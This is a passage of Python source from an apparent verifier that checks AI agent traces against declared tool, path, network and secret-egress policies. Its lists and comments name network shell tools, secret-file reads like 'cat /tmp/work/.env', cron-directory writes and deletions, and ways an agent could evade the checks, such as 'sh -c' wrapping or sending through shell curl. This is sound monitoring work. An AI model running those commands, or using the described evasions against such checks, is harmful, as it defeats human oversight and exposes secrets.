    """Every event in a file or a directory, with the errors and the files that held nothing.

    `notes` is optional and collects one sentence per file that was read and yielded no
    events. That is not an error - the file parsed - but it is the difference between "your
    export held nothing" and "your export could not be read", and a reader who is handed
    "0 events in 3 file(s)" cannot tell them apart.
    """
    duplicates, not_regular = [], []
    files = session_files(path, duplicates, not_regular)
    if notes is not None:
        for kept, again in duplicates:
            notes.append(f"{again} is the same file as {kept}, listed twice in {path}: read once, "
                         f"because one file is one piece of evidence")
        for odd in not_regular:
            notes.append(f"{odd} is not a regular file, so it was not read: reading a named pipe or a "
                         f"device waits for a writer that may never come, and the run would hang "
                         f"instead of reporting")
    ambiguous = ambiguous_session_names(files)
    if ambiguous:
        raise ValueError(ambiguous)
    events = []
    errors = []
    for file_index, full in enumerate(files):
        try:
            raw = read_evidence_bytes(full)
        except OSError as exc:
            # A symlink that points at itself is a mistake a person makes while tidying a folder,
            # and it answered with an OSError traceback: the tool admitting it did not consider the
            # input, with no sentence and no exit code a script can act on.
            raise ValueError(f"cannot read {full}: {exc.strerror or exc}")

        text, faults, encoding = decode_evidence_and_faults(raw)
        if faults:
            errors.append({
                "source": "sha256:" + hashlib.sha256(text.strip().encode("utf-8")).hexdigest()[:16],
                "file": file_index + 1,
                "line": 0,
                "error": (f"{faults} byte(s) of this file are not valid {encoding}: they were replaced "
                          f"with U+FFFD, so the report hashes the replaced text and not the bytes on "
                          f"disk. Re-export the trace as UTF-8, or pass --allow-parse-errors to report "
                          f"on it anyway"),
            })
        if looks_like_a_policy(text):
            if notes is not None:
                notes.append(f"{os.path.basename(full)} is a policy, not evidence: it was not read, and "
                             f"the policy you passed is the one being checked")
            continue
        if looks_like_a_report(text):
            errors.append({
                "source": "sha256:" + hashlib.sha256(text.strip().encode("utf-8")).hexdigest()[:16],
                "file": file_index + 1,
                "line": 0,
                "error": "this is a pramana report, not evidence: keep reports out of the evidence path",
            })
            continue
        before = len(events)
        before_errors = len(errors)
        events.extend(events_from_text(text, len(events), file_index, errors, readers))
        # "was read and held no events" is a statement about the file, and it is not true when
        # the reason there are no events is that its lines were rejected: the error already says
        # what happened, and the note would read as a second, milder explanation.
        if notes is not None and len(events) == before and len(errors) == before_errors:
            notes.append(f"{full} was read and held no events")
    order_events(events)
    return files, events, errors


# ---------------------------------------------------------------------------
# Policy
# ---------------------------------------------------------------------------

OUTBOUND_TOOLS = {"email", "send_email", "slack", "slack_post", "http_post", "webhook", "upload", "gmail_send", "post"}
NETWORK_TOOLS = {"web_fetch", "browser", "http_get", "fetch", "curl", "requests"}

POLICY_KEYS = {"id", "declared"}
DECLARED_KEYS = {"tools", "paths", "network", "limits", "require_approval", "data"}
TOOLS_KEYS = {"allow", "deny", "write", "read", "network", "outbound"}
PATHS_KEYS = {"write_allow", "read_deny"}
NETWORK_KEYS = {"allow_domains"}
LIMITS_KEYS = {"max_tool_calls", "max_outbound", "max_repeats"}
DATA_KEYS = {"forbid_secret_egress"}


def write_text(path: str, text: str) -> str:
    """Write a file, returning "" or a sentence saying why it could not be written.

    A traceback in place of a sentence is the same defect as a silent pass: the
    reader cannot tell a path typo from a bug in the tool.
    """
    try:
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(text)
        return ""
    except IsADirectoryError:
        return f"{path} is a directory"
    except OSError as exc:
        return f"{path}: {exc.strerror or exc}"


def parse_policy_text(text: str, where: str = "policy") -> dict:
    """A policy from text, refusing a key that appears twice.

    The evidence reader has refused a repeated key since it met one: two readers of the same line
    disagree about its value, so the line cannot be evidence. A policy had no such rule, and
    `"deny": ["shell"], "deny": ["email"]` - a merge artefact, or an edit that left the old line
    above the new one - silently kept the last list, so the shell denial the author could see in
    the file was not in the policy the verifier read, and the run came back within-policy.

    One function, so the page and the command line cannot disagree about it: the page parses the
    pasted policy with this and shows the same sentence the command line refuses with.
    """
    try:
        return json.loads(text, object_pairs_hook=_duplicate_in)
    except _DuplicateKey as exc:
        raise ValueError(
            f"{where} names the key {exc.key!r} twice in one object: the last one would win "
            "silently, so the clause a reader can see in the file may not be the clause this tool "
            "reads. Remove one of them")
    except json.JSONDecodeError as exc:
        raise ValueError(f"{where} is not valid JSON: {exc.msg} (line {exc.lineno}, column {exc.colno})")


def load_policy(path: str) -> dict:
    try:
        with open(path, "rb") as fh:
            raw = fh.read()
    except FileNotFoundError:
        raise
    except IsADirectoryError:
        raise ValueError(f"{path} is a directory; a policy is a JSON file")
    except OSError as exc:
        raise ValueError(f"{path}: {exc.strerror or exc}")
    # A policy is read through the same decoder the evidence is: a Windows editor that saved
    # it as UTF-16 used to fail with a codec message naming no file and no remedy, and a policy
    # holding a latin-1 byte failed the same way. The decode is shared, so the fault sentence
    # is the one the evidence side already uses.
    text, faults, encoding = decode_evidence_and_faults(raw)
    if faults:
        raise ValueError(f"{path} is not valid {encoding}: {faults} byte(s) were replaced with "
                         f"U+FFFD, and a policy that had to be repaired to parse is not the policy "
                         f"its author wrote. Save it as UTF-8 and run again")
    policy = parse_policy_text(text, where=path)
    if not isinstance(policy, dict):
        raise ValueError("policy must be a JSON object")
    policy.setdefault("id", os.path.basename(path))
    policy.setdefault("declared", {})
    return policy


def policy_problem(policy) -> str:
    """A structural problem that makes the policy unusable, or "" when there is none.

    This is separate from the warnings: a policy whose `declared` is a list, or
    whose allow list is a string, cannot be checked the way its author meant,
    and running it would produce a verdict that looks real and is not.
    """
    if not isinstance(policy, dict):
        return "a policy must be a JSON object"
    declared = policy.get("declared")
    if declared is None:
        # nothing declared means nothing can fire, and a run that checks nothing
        # must not come back as a clean verdict: an empty policy is not a pass,
        # for the same reason an empty trace is not one
        return "policy has no declared block: with nothing declared, nothing can be checked"
    if not isinstance(declared, dict):
        return "declared must be an object"
    if not declared:
        return "declared is empty: with nothing declared, nothing can be checked"
    for section in ("tools", "paths", "network", "limits", "data"):
        block = declared.get(section)
        if block is not None and not isinstance(block, dict):
            return f"declared.{section} must be an object"
    tools = declared.get("tools") or {}
    for key in ("allow", "deny", "write", "read", "network", "outbound"):
        value = tools.get(key)
        if value is not None and not isinstance(value, list):
            return f"declared.tools.{key} must be a list of tool names, not {type(value).__name__}"
    for key in ("write_allow", "read_deny"):
        value = (declared.get("paths") or {}).get(key)
        if value is not None and not isinstance(value, list):
            return f"declared.paths.{key} must be a list of patterns"
    value = (declared.get("network") or {}).get("allow_domains")
    if value is not None and not isinstance(value, list):
        return "declared.network.allow_domains must be a list of domains"
    value = declared.get("require_approval")
    if value is not None and not isinstance(value, list):
        return "declared.require_approval must be a list of tool names"
    limits = declared.get("limits") or {}
    for key in ("max_tool_calls", "max_outbound", "max_repeats"):
        value = limits.get(key)
        if value is None:
            continue
        # True is an int in Python, and a negative budget is not a budget: both
        # would be read as a number the author did not mean
        if isinstance(value, bool) or not isinstance(value, int):
            return f"declared.limits.{key} must be a whole number"
        if key == "max_repeats" and value < 1:
            return "declared.limits.max_repeats must be at least 1: a limit of 0 would make the first call a repeat"
        if value < 0:
            return f"declared.limits.{key} must not be negative"
    return ""


# Which declared clause each check reads. A check whose clause is absent from the policy has
# nothing to compare against, so it cannot fire however the agent behaves - and a reader looking at
# ten checks and a clean verdict has no way to tell that from ten checks that were satisfied.
CHECK_CLAUSES = {
    "PRM-001": ("tools", "allow"),
    "PRM-002": ("tools", "deny"),
    "PRM-003": ("paths", "write_allow"),
    "PRM-004": ("paths", "read_deny"),
    "PRM-005": ("network", "allow_domains"),
    "PRM-006": ("limits", "max_tool_calls"),
    "PRM-007": ("limits", "max_outbound"),
    "PRM-008": ("require_approval", None),
    "PRM-009": ("data", "forbid_secret_egress"),
    "PRM-010": ("limits", "max_repeats"),
}


def unreachable_checks(policy: dict) -> list:
    """(check, clause) for every check this policy leaves with nothing to compare against.

    The evidence cannot make a check fire when the policy declares nothing for it to violate. That
    is not a fault in the policy - a policy need not bound everything - but it is the difference
    between "ten checks found nothing" and "six checks ran and four had nothing to read", and the
    coverage line must not leave a reader to guess which they are looking at.
    """
    declared = policy.get("declared") or {}
    missing = []
    for check in sorted(CHECK_CLAUSES):
        section, key = CHECK_CLAUSES[check]
        block = declared.get(section)
        if key is None:
            present = block not in (None, [], {})
        else:
            present = isinstance(block, dict) and block.get(key) not in (None, [], {})
        if not present:
            missing.append((check, f"declared.{section}" + (f".{key}" if key else "")))
    return missing


def validate_policy(policy: dict) -> list:
    """Names every clause the verifier cannot use.

    A check that silently stops checking is worse than one that fails: a typo in
    the policy would otherwise turn into a clean verdict.
    """
    warnings = []
    # the verifier reads exactly two keys at the top level, so anything else is a
    # clause it cannot use - the same rule the sections get, one level up. A
    # top-level typo is the easiest one to make and the quietest to miss.
    for key in sorted(policy):
        if key not in POLICY_KEYS:
            warnings.append(f"unknown clause {key} at the top level is ignored")
    declared = policy.get("declared")
    if not isinstance(declared, dict):
        warnings.append("declared must be an object")
        return warnings
    for key in sorted(declared):
        if key not in DECLARED_KEYS:
            warnings.append(f"unknown clause declared.{key} is ignored")
    for section, allowed in (("tools", TOOLS_KEYS), ("paths", PATHS_KEYS), ("network", NETWORK_KEYS),
                             ("limits", LIMITS_KEYS), ("data", DATA_KEYS)):
        block = declared.get(section)
        if block is None:
            continue
        if not isinstance(block, dict):
            warnings.append(f"declared.{section} must be an object")
            continue
        for key in sorted(block):
            if key not in allowed:
                warnings.append(f"unknown clause declared.{section}.{key} is ignored")
    tools = declared.get("tools") or {}
    # An empty allow list is not a missing one: it is a policy in which nothing is allowed,
    # so every tool call is a violation. The warning said "no allow list and no deny list, so
    # no tool check can fire" for both shapes, which is the opposite of what the verifier
    # does with the first - and a reader who believed it would delete a clause that was
    # working. The same confusion ran through the path clauses below.
    allow_tools = tools.get("allow")
    deny_tools = tools.get("deny")
    if allow_tools is None and deny_tools is None:
        warnings.append("declared.tools has no allow list and no deny list, so no tool check can fire")
    elif isinstance(allow_tools, list) and not allow_tools:
        warnings.append("declared.tools.allow is an empty list, so every tool call is a violation")
    if not declared:
        warnings.append("declared is empty: this policy checks nothing")
    for key in ("max_tool_calls", "max_outbound", "max_repeats"):
        value = (declared.get("limits") or {}).get(key)
        if value is None:
            continue
        if isinstance(value, bool) or not isinstance(value, int):
            warnings.append(f"declared.limits.{key} must be a whole number")
        elif key == "max_repeats" and value < 1:
            warnings.append("declared.limits.max_repeats must be at least 1: a limit of 0 would make the first call a repeat")
        elif value < 0:
            warnings.append(f"declared.limits.{key} must not be negative")
    # a tool in both lists is a clause that never applies: the deny is checked
    # first, so the allow entry beside it can never make the tool allowed. A
    # reader would take the pair for "allowed unless denied" and be wrong.
    allow = tools.get("allow")
    deny = tools.get("deny")
    if isinstance(allow, list) and isinstance(deny, list):
        for name in sorted({str(t) for t in allow} & {str(t) for t in deny}):
            warnings.append(
                f"declared.tools.{name} is in both allow and deny: the deny wins, so the allow entry never applies")
    # A pattern that cannot match what the check compares against is a clause that
    # looks protective and is not: the reader sees a rule, the verifier sees a rule
    # that never applies, and the verdict comes back clean either way.
    paths = declared.get("paths") or {}
    for key in ("write_allow", "read_deny"):
        entries = paths.get(key)
        if entries is None:
            continue
        if not isinstance(entries, list):
            warnings.append(f"declared.paths.{key} must be a list of patterns")
            continue
        if not entries:
            if key == "write_allow":
                # an empty allow list allows nothing, so every write is outside it and the
                # check fires on all of them: the old message said no path check fires here
                warnings.append(f"declared.paths.{key} is an empty list, so every write is outside it")
            else:
                warnings.append(f"declared.paths.{key} is an empty list, so it denies nothing and no read check fires")
            continue
        for position, entry in enumerate(entries, 1):
            if not isinstance(entry, str):
                # str() of a dict or a number is a pattern that matches no path, and the read_deny
                # direction is the one that stands between a trace and a private key: an object
                # written the way a clause is spelled elsewhere left a read of /tmp/work/.env clean.
                shown = json.dumps(entry)
                if len(shown) > 60:
                    shown = shown[:57] + "..."
                effect = ("denies nothing and a read it was meant to stop reads as clean"
                          if key == "read_deny" else "allows nothing, so a write under it is outside the allow list")
                warnings.append(
                    f"declared.paths.{key} entry {position} is {shown}, not a path pattern: the check compares "
                    f"paths as strings, so this entry {effect}")
                continue
            text = str(entry)
            if text != text.strip():
                warnings.append(
                    f"declared.paths.{key} entry {text!r} has a leading or trailing space: the check compares "
                    "paths exactly, so this entry matches nothing")
            if text.endswith("/") or text.endswith("\\"):
                # It matched nothing at all, and the sentence said it matched the directory's own
                # path: evidence paths are compared without a trailing separator, so a policy
                # written as "/tmp/work/" allowed no write under /tmp/work and denied no read
                # under it, while telling its author it covered the directory.
                warnings.append(
                    f"declared.paths.{key} entry {text} ends with a separator and has no pattern after it: "
                    "evidence paths are compared without a trailing separator, so this entry matches nothing "
                    f"at all. Write {text}** for the files under it, or {text.rstrip('/').rstrip(chr(92))} "
                    "for the directory itself")
            if text.startswith("~"):
                warnings.append(
                    f"declared.paths.{key} entry {text} starts with ~, which the verifier never expands: "
                    "it can only match a path the evidence states with a literal tilde")
    network = declared.get("network") or {}
    domains = network.get("allow_domains")
    if isinstance(domains, list) and not domains:
        # same shape as the tool and write clauses: an empty allow list allows nothing, so
        # the network check fires on every call rather than being switched off
        warnings.append("declared.network.allow_domains is an empty list, so every network call is outside it")
    if isinstance(domains, list):
        for entry in domains:
            text = str(entry)
            if text != text.strip():
                # the same fault the tool clauses and the path clauses already guard: a stray space
                # in a diff is invisible, and a host entry with one matches nothing at all
                warnings.append(
                    f"declared.network.allow_domains entry {text!r} has a leading or trailing space: the check "
                    "compares hosts exactly, so this entry can never match")
            if text.strip().endswith("."):
                # hosts are compared without their trailing dot, so a policy written with one allows
                # nothing - the mirror of the trailing-separator guard on the path clauses
                stripped = text.strip().rstrip(".")
                warnings.append(
                    f"declared.network.allow_domains entry {text} ends with a dot: hosts are compared without "
                    f"one, so this entry matches nothing. Write {stripped}")
            if "://" in text or "/" in text:
                warnings.append(
                    f"declared.network.allow_domains entry {text} is a URL, not a host: the check compares "
                    "hosts exactly, so this entry can never match")
            elif "*" in text:
                warnings.append(
                    f"declared.network.allow_domains entry {text} contains a wildcard, and the check compares "
                    "hosts exactly, so this entry can never match")
    # Every clause that names tools compares names exactly, so an entry that is not a name, or
    # that carries a space, is a clause that cannot fire. Found three ways in one pass: a deny
    # written as [{"tool": "shell"}] denied nothing and a shell call reading a private key came
    # back within-policy; the same object in require_approval made a write that needed approval
    # pass with nothing said; and a trailing space did both of those, invisibly, in a diff.
    # The deny and approval directions are holes, the allow direction only makes the check
    # stricter, and the sentence says which one the reader has.
    named_clauses = [
        ("declared.tools.allow", tools.get("allow"), "allows nothing"),
        ("declared.tools.deny", tools.get("deny"), "denies nothing"),
        ("declared.tools.write", tools.get("write"), "puts no tool in the write group"),
        ("declared.tools.read", tools.get("read"), "puts no tool in the read group"),
        ("declared.tools.network", tools.get("network"), "puts no tool in the network group"),
        ("declared.tools.outbound", tools.get("outbound"), "puts no tool in the outbound group"),
        ("declared.require_approval", declared.get("require_approval"), "requires no approval for the tool it names"),
    ]
    for where, entries, effect in named_clauses:
        if not isinstance(entries, list):
            continue
        for position, entry in enumerate(entries, 1):
            if not isinstance(entry, str):
                shown = json.dumps(entry)
                if len(shown) > 60:
                    shown = shown[:57] + "..."
                warnings.append(
                    f"{where} entry {position} is {shown}, not a tool name: the check compares tool names as "
                    f"strings, so this entry {effect}")
            elif entry != entry.strip():
                if not entry.strip():
                    warnings.append(
                        f"{where} entry {position} is empty: the check compares tool names exactly, so this "
                        f"entry {effect}")
                else:
                    warnings.append(
                        f"{where} entry {entry!r} has a leading or trailing space: the check compares tool "
                        f"names exactly, so this entry {effect}")
    # An approval clause naming a tool the allow list does not include never decides anything: the
    # call already fires PRM-001 for being outside the list, so the approval changes no outcome. It
    # reads as protection in a policy review and is not one.
    allow_names = {str(t).strip().casefold() for t in (tools.get("allow") or []) if isinstance(t, str)}
    approvals = declared.get("require_approval")
    if allow_names and isinstance(approvals, list):
        for entry in approvals:
            if isinstance(entry, str) and entry.strip() and entry.strip().casefold() not in allow_names:
                warnings.append(
                    f"declared.require_approval entry {entry.strip()} is not in declared.tools.allow: a call to it "
                    "is already outside the allow list, so this entry never decides anything. Add the tool to the "
                    "allow list, or drop the approval entry")
    # A boolean clause given a string or a number is read by Python's truthiness, and "false" is
    # a non-empty string: a reader who wrote it meant the check off and got it on. Naming the
    # reading is the only way they can see which of the two they got.
    data_block = declared.get("data")
    if isinstance(data_block, dict) and "forbid_secret_egress" in data_block:
        value = data_block["forbid_secret_egress"]
        if not isinstance(value, bool):
            read_as = "on, so the check fires" if value else "off, so the check never fires"
            warnings.append(
                f"declared.data.forbid_secret_egress is {json.dumps(value)}, not true or false: it was read as "
                f"{read_as}. Write true or false")
    approvals = declared.get("require_approval")
    if approvals is not None and not isinstance(approvals, list):
        warnings.append("declared.require_approval must be a list of tool names")
    for key in ("write", "read", "network", "outbound"):
        value = tools.get(key)
        if value is not None and not isinstance(value, list):
            warnings.append(f"declared.tools.{key} must be a list of tool names")
    return warnings


def report_problem(report) -> str:
    """A structural problem that makes a report unusable for export, or "".

    A file that is not a pramana report would otherwise export a tidy, empty
    SARIF log with exit 0: a wrong input that reads as a clean result, which is
    the one failure this tool exists to prevent.
    """
    if not isinstance(report, dict):
        return "a report must be a JSON object"
    violations = report.get("violations")
    if not isinstance(violations, list):
        return "the file has no violations list, so it is not a pramana report"
    for index, violation in enumerate(violations):
        if not isinstance(violation, dict):
            return f"violations[{index}] is not an object"
        for key in ("check", "agent", "event"):
            if key not in violation:
                return f"violations[{index}] has no {key}, so it is not a pramana violation"
        if violation["check"] not in CHECKS:
            return f"violations[{index}] names {violation['check']}, which this version does not know"
    return ""


def normalise_path(value: str) -> str:
    """Lexically resolve a path before it is matched against a policy.

    Without this, /tmp/work/../etc/cron.d/x matches the pattern /tmp/work/** and
    a write that escapes the declared directory is never reported. Windows
    separators are folded to / so the same rule reads one way.
    """
    path = str(value or "").strip().strip("\"'")
    if not path:
        return ""
    return posixpath.normpath(path.replace("\\", "/"))


def glob_match(pattern: str, value: str) -> bool:
    """Minimal glob: ** spans separators, * does not, and a leading **/ may match no directory."""
    # `**/.env` has to match a bare `.env`: ** covers zero directories as well as many, and an
    # agent reading the file beside its own working directory is reading the same denied file.
    # The shorter forms are worked out once per pattern rather than once per path: with 100,000
    # paths against a two-pattern deny list, slicing the pattern and re-looking it up was the
    # largest single cost in a verification (measured 2026-12-31 at 316,536 calls to this
    # function on a 100,000-event trace).
    for regex in glob_regexes(pattern):
        if regex.fullmatch(value) is not None:
            return True
    return False


@functools.lru_cache(maxsize=512)
def glob_regex(pattern: str):
    """The compiled form of one glob pattern.

    Compiled once and kept: a trace with 20,000 reads against a two-pattern deny
    list would otherwise rebuild the same two regexes 20,000 times.
    """
    regex = ""
    i = 0
    while i < len(pattern):
        if pattern[i:i + 2] == "**":
            regex += ".*"
            i += 2
        elif pattern[i] == "*":
            regex += "[^/]*"
            i += 1
        elif pattern[i] == "?":
            regex += "."
            i += 1
        else:
            regex += re.escape(pattern[i])
            i += 1
    return re.compile(regex)


@functools.lru_cache(maxsize=8192)
def _glob_match(pattern: str, value: str) -> bool:
    """Kept for callers that hold one pattern and one value: one compiled match, no list."""
    return glob_regex(pattern).fullmatch(value) is not None


@functools.lru_cache(maxsize=512)
def glob_regexes(pattern: str) -> tuple:
    """Every regex one pattern needs, compiled once per pattern.

    A pattern whose leading `**/` may match no directory needs one regex per shorter form, and
    which forms it needs is a property of the pattern alone. Caching the pair (pattern, value)
    instead - which is what this did - put a 100,000-entry working set through an 8,192-entry
    cache and recomputed the same pattern strings on every miss.
    """
    forms = [pattern]
    while forms[-1].startswith("**/"):
        forms.append(forms[-1][3:])
    return tuple(glob_regex(form) for form in forms)


@functools.lru_cache(maxsize=512)
def lower_patterns(patterns: tuple) -> tuple:
    """The lowercased form of a pattern list, worked out once per list."""
    return tuple(str(pattern).lower() for pattern in patterns)


@functools.lru_cache(maxsize=512)
def glob_union(patterns: tuple):
    """One compiled pattern that matches any of these globs, or None for no patterns.

    `any_match_str` runs on every path of every event, and a policy with three deny patterns paid
    three fullmatches per path: measured 2026-12-31, a 20,000-event trace made 100,000 fullmatch
    calls, 52,000 of them through this path. The alternatives are the same regexes `glob_regexes`
    produces, each grouped, so the answer is identical - the determinism gate and the published
    example hashes would catch it if it were not.
    """
    parts = []
    for pattern in patterns:
        for regex in glob_regexes(pattern):
            parts.append("(?:%s)" % regex.pattern)
    return re.compile("|".join(parts)) if parts else None


def is_windows_path(value: str) -> bool:
    """A path shaped like Windows names one: a drive letter, or a UNC share."""
    text = str(value or "")
    return bool(WINDOWS_DRIVE.match(text)) or text.startswith("//")


def any_match(patterns, value, ignore_case: bool = False) -> bool:
    return any_match_str([str(p) for p in patterns or []], value, ignore_case)


def any_match_str(patterns, value, ignore_case: bool = False) -> bool:
    """any_match for patterns already turned into strings.

    `verify` calls this once per path on every event, so converting the same policy
    patterns to strings 40,000 times in a run was work with one answer: the caller
    converts them once and passes the result.
    """
    # Windows paths are case-insensitive by definition: c:/work and C:/WORK are
    # the same directory. Matching an allow list case-sensitively against them
    # reports a legitimate write as outside the declared paths. This is not the
    # allow-list widening the comment below warns about - it is reading a Windows
    # path the way Windows reads it, and it applies only to values shaped like
    # one, so a POSIX policy keeps its case sensitivity.
    if not ignore_case and is_windows_path(value):
        ignore_case = True
    if ignore_case:
        # macOS and Windows treat .ENV and .env as one file, so a deny list that
        # only matches lowercase would report a secret read as clean. A deny list
        # is widened here on purpose; an allow list is not, because widening an
        # allow list is the unsafe direction.
        value = str(value or "").lower()
        patterns = lower_patterns(tuple(patterns))
    union = glob_union(tuple(patterns))
    return union is not None and union.fullmatch(value) is not None


# ---------------------------------------------------------------------------
# The verifier
# ---------------------------------------------------------------------------


def declared_root_named(path: str, patterns) -> str:
    """The declared pattern whose root the path names exactly, or "".

    `/tmp/work/**` covers what is inside the root, not the root itself, so a write that names the
    directory is flagged - a directory is not a file - but the sentence has to say which clause
    it is talking about, or it reads as the tool failing to see the declaration.
    """
    for pattern in patterns:
        text = str(pattern)
        if text.endswith("/**") and text[:-3].rstrip("/") == path:
            return text
    return ""


# The command words that read a file's bytes. `ls`, `stat`, `test` and `rm` are not here: they
# name a path without reading what is in it, and a check that called those reads would fire on
# every tidy-up script.
READ_COMMANDS = {
    "cat", "tac", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "ag", "awk",
    "sed", "sort", "uniq", "cut", "strings", "base64", "xxd", "od", "hexdump", "jq", "cp", "mv",
    "scp", "rsync", "tar", "zip", "gzip", "gunzip", "diff", "md5sum", "sha1sum", "sha256sum",
    "openssl", "python", "python3", "perl", "ruby", "node", "source", ".",
}
COMMAND_KEYS = ("command", "cmd", "script", "shell", "bash")
COMMAND_PREFIXES = {"sudo", "env", "time", "nohup", "exec", "command", "xargs"}
COMMAND_SEPARATORS = {";", "&&", "||", "|", "&", "(", ")", "\n"}


# The tools whose argument is a command they run. A call carrying a command-shaped field is not
# necessarily running it: `write_file` with {"path": "run.sh", "command": "cat /tmp/work/.env"} writes
# a script, and scanning it fired PRM-004 for a read that never happened - measured, and the kind of
# false positive that gets a check switched off. So a command is read only when the tool executes one,
# or when the call carries nothing else it could be doing: no path it writes and no text it describes.
EXECUTOR_TOOLS = {"shell", "bash", "sh", "zsh", "exec", "execute", "run", "terminal", "cmd",
                  "command", "subprocess", "python", "python3", "node", "powershell", "pwsh"}


# The argument keys that carry text a tool stores or describes rather than runs. They are read from
# the flattened arguments, because that is where a nested `args` object ends up.
TEXT_ARGUMENT_MARKERS = ("text=", "content=", "body=", "message=", "summary=", "prompt=")


def executes_a_command(event: dict) -> bool:
    """Whether this call runs the command in its arguments, rather than storing or describing it."""
    tool = str(event.get("tool") or "").casefold()
    if tool in EXECUTOR_TOOLS:
        return True
    if event.get("path"):
        return False
    arguments = event.get("args") or ""
    if any(marker in arguments for marker in TEXT_ARGUMENT_MARKERS):
        return False
    return bool(command_of(arguments))


def command_tokens(command: str) -> list:
    """The command split into shell words, once per event.

    Four rules read a command string - reads, writes, destinations and egress - and each used to
    split it again. On a trace of 100,000 shell calls that is 400,000 splits of the same string.
    """
    return SPLIT_WHITESPACE.split(command)


def command_of(args: str) -> str:
    """The command string a call carries, or "".

    `args` is flattened to `key=value` pairs, so the value of the command key is everything after
    the marker; a JSON payload flattened this way keeps its spaces, which the token scan needs.
    """
    text = args or ""
    for key in COMMAND_KEYS:
        marker = key + "="
        start = text.find(marker)
        while start != -1:
            if start == 0 or text[start - 1] in " {,;":
                return text[start + len(marker):].strip()
            start = text.find(marker, start + 1)
    return ""


# A shell running a program string is how a tool call wraps anything the caller is unsure of, so
# `sh -c "cat /tmp/work/.env"` was the cheap evasion of the rule below: the path is inside a quoted
# argument, not a standalone token. One level of that indirection is read; a shell inside a shell is
# named as a limit in docs/CHECKS.md rather than chased.
SHELL_WORDS = {"sh", "bash", "dash", "zsh", "ksh"}


# The command words that write a file, and how each names its destination: the last argument for
# cp/mv/ln/install, every argument for the ones that write what they are given, and `of=` for dd.
WRITE_COMMANDS = {"cp", "mv", "ln", "install", "rsync", "tee", "touch", "mkdir", "truncate", "dd"}
WRITE_ALL_ARGS = {"tee", "touch", "mkdir"}
# Deleting a file writes the directory it lives in: `rm -rf /etc/cron.d` under a policy that declares
# one write root removed a cron directory with nothing reported, and `truncate -s 0` was in the list
# above, so its size argument was read as a path and the file it truncated was reported beside it.
DELETE_COMMANDS = {"rm", "rmdir", "unlink", "shred"}

# An editor rewrites its input only when it is told to edit in place, so `sed` is a writer only
# with -i (or --in-place, or -i.bak). Without that reading, `sed -i s/a/b/ /etc/hosts` wrote a
# file outside the declared directory and nothing was reported.
IN_PLACE_EDITORS = {"sed", "perl", "ruby", "ex", "ed"}
# A mode or owner change writes the file it names, even though no byte of content moves.
MODE_COMMANDS = {"chmod", "chown", "chgrp", "chattr", "setfacl"}
# An archive command writes the archive it names, which in tar hides behind a bundled flag
# (`czf`): the flag decides both that it writes and where.
ARCHIVE_COMMANDS = {"tar", "zip"}
# a redirect to one of these opens a device, not a file
DISCARDED_DESTINATIONS = {"/dev/null", "/dev/stdout", "/dev/stderr", "/dev/stdin"}
TAR_LETTERS = set("czjJvfrutxphmS")


# The command words that send something somewhere. A URL mentioned by `echo` is text; the same URL
# after `curl` is a destination, and treating the two the same fired PRM-005 on a command that only
# printed a link.
NETWORK_CLIENTS = {
    "curl", "wget", "http", "https", "httpie", "xh", "nc", "ncat", "netcat", "socat", "ssh", "scp",
    "sftp", "ftp", "telnet", "rsync", "dig", "nslookup", "host", "ping", "traceroute", "telnet",
    "git",
}
# `git` reaches the network only for the subcommands that talk to a remote: `git push
# https://host/x` sends the repository, while `git remote add origin https://host/x` only writes a
# line of config, and reading the URL as a destination would fire on the second one.
GIT_SEND_SUBCOMMANDS = {"push", "fetch", "pull", "clone", "ls-remote", "submodule", "archive"}


GIT_FLAGS_WITH_A_VALUE = {"-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path",
                          "--config-env"}


# A network client writes the file it downloads to, and the destination is a flag's argument:
# `curl -o /etc/cron.d/y https://api.example.org/x` wrote a cron file outside the declared root with
# nothing reported. curl and wget spell the flag differently, and the letter matters - curl's `-O`
# writes into the working directory under the remote name and names no path.
DOWNLOAD_FLAGS = {
    "curl": {"-o": False, "--output": False, "--output-dir": True},
    "wget": {"-O": False, "--output-document": False, "-P": True, "--directory-prefix": True},
    "http": {"-o": False, "--output": False},
    "httpie": {"-o": False, "--output": False},
    "xh": {"-o": False, "--output": False},
}


def command_downloads(tokens) -> list:
    """(path, client, is_dir) for each file a network client downloads into, once each."""
    found = []
    seen = set()
    client = ""
    for position, token in enumerate(tokens):
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            client = ""
            continue
        if bare in COMMAND_PREFIXES:
            continue
        if not client:
            client = bare if bare in DOWNLOAD_FLAGS else ""
            continue
        flags = DOWNLOAD_FLAGS.get(client) or {}
        destination, is_dir = "", False
        if bare in flags:
            if position + 1 < len(tokens):
                destination = tokens[position + 1].strip("'\"")
                is_dir = flags[bare]
        else:
            for flag, directory in flags.items():
                if flag.startswith("-") and not flag.startswith("--") and bare.startswith(flag) \
                        and len(bare) > len(flag):
                    destination = bare[len(flag):]
                    is_dir = directory
                    break
        if not destination:
            continue
        candidate = normalise_path(destination)
        if candidate and candidate not in seen:
            seen.add(candidate)
            found.append((candidate, client, is_dir))
    return found


# A shell command that sends is an outbound call, and the budget has to count it: `max_outbound: 2`
# let an agent post a hundred times through `shell` + `curl -d` without a finding, because the
# outbound group is a list of tool names and the tool here is `shell`.
SEND_FLAGS = {"-d", "--data", "--data-binary", "--data-raw", "--data-urlencode", "--data-ascii",
              "-F", "--form", "-T", "--upload-file", "--post-data", "--post-file"}
SEND_METHODS = {"POST", "PUT", "PATCH"}
SEND_CLIENTS = {"scp", "rsync", "sftp", "ftp"}


def command_sends(command: str, tokens=None) -> bool:
    """Whether this command sends data somewhere, rather than only fetching it."""
    tokens = _tokens_for(command) if tokens is None else tokens
    client = ""
    for position, token in enumerate(tokens):
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            client = ""
            continue
        if bare in COMMAND_PREFIXES:
            continue
        if not client:
            client = bare if bare in NETWORK_CLIENTS else ""
            if client and client in SEND_CLIENTS:
                return True
            continue
        if client == "git":
            if _git_sends(tokens):
                return True
            continue
        if bare in SEND_FLAGS:
            return True
        if bare in ("-X", "--request") and position + 1 < len(tokens):
            if tokens[position + 1].strip("'\"").upper() in SEND_METHODS:
                return True
        if bare.startswith("--request=") and bare.split("=", 1)[1].upper() in SEND_METHODS:
            return True
    return False


def _git_sends(tokens) -> bool:
    """Whether this git command talks to a remote, rather than reading or writing config."""
    expecting_value = False
    for token in tokens:
        bare = token.strip("'\"")
        if bare in COMMAND_SEPARATORS:
            return False
        if expecting_value:
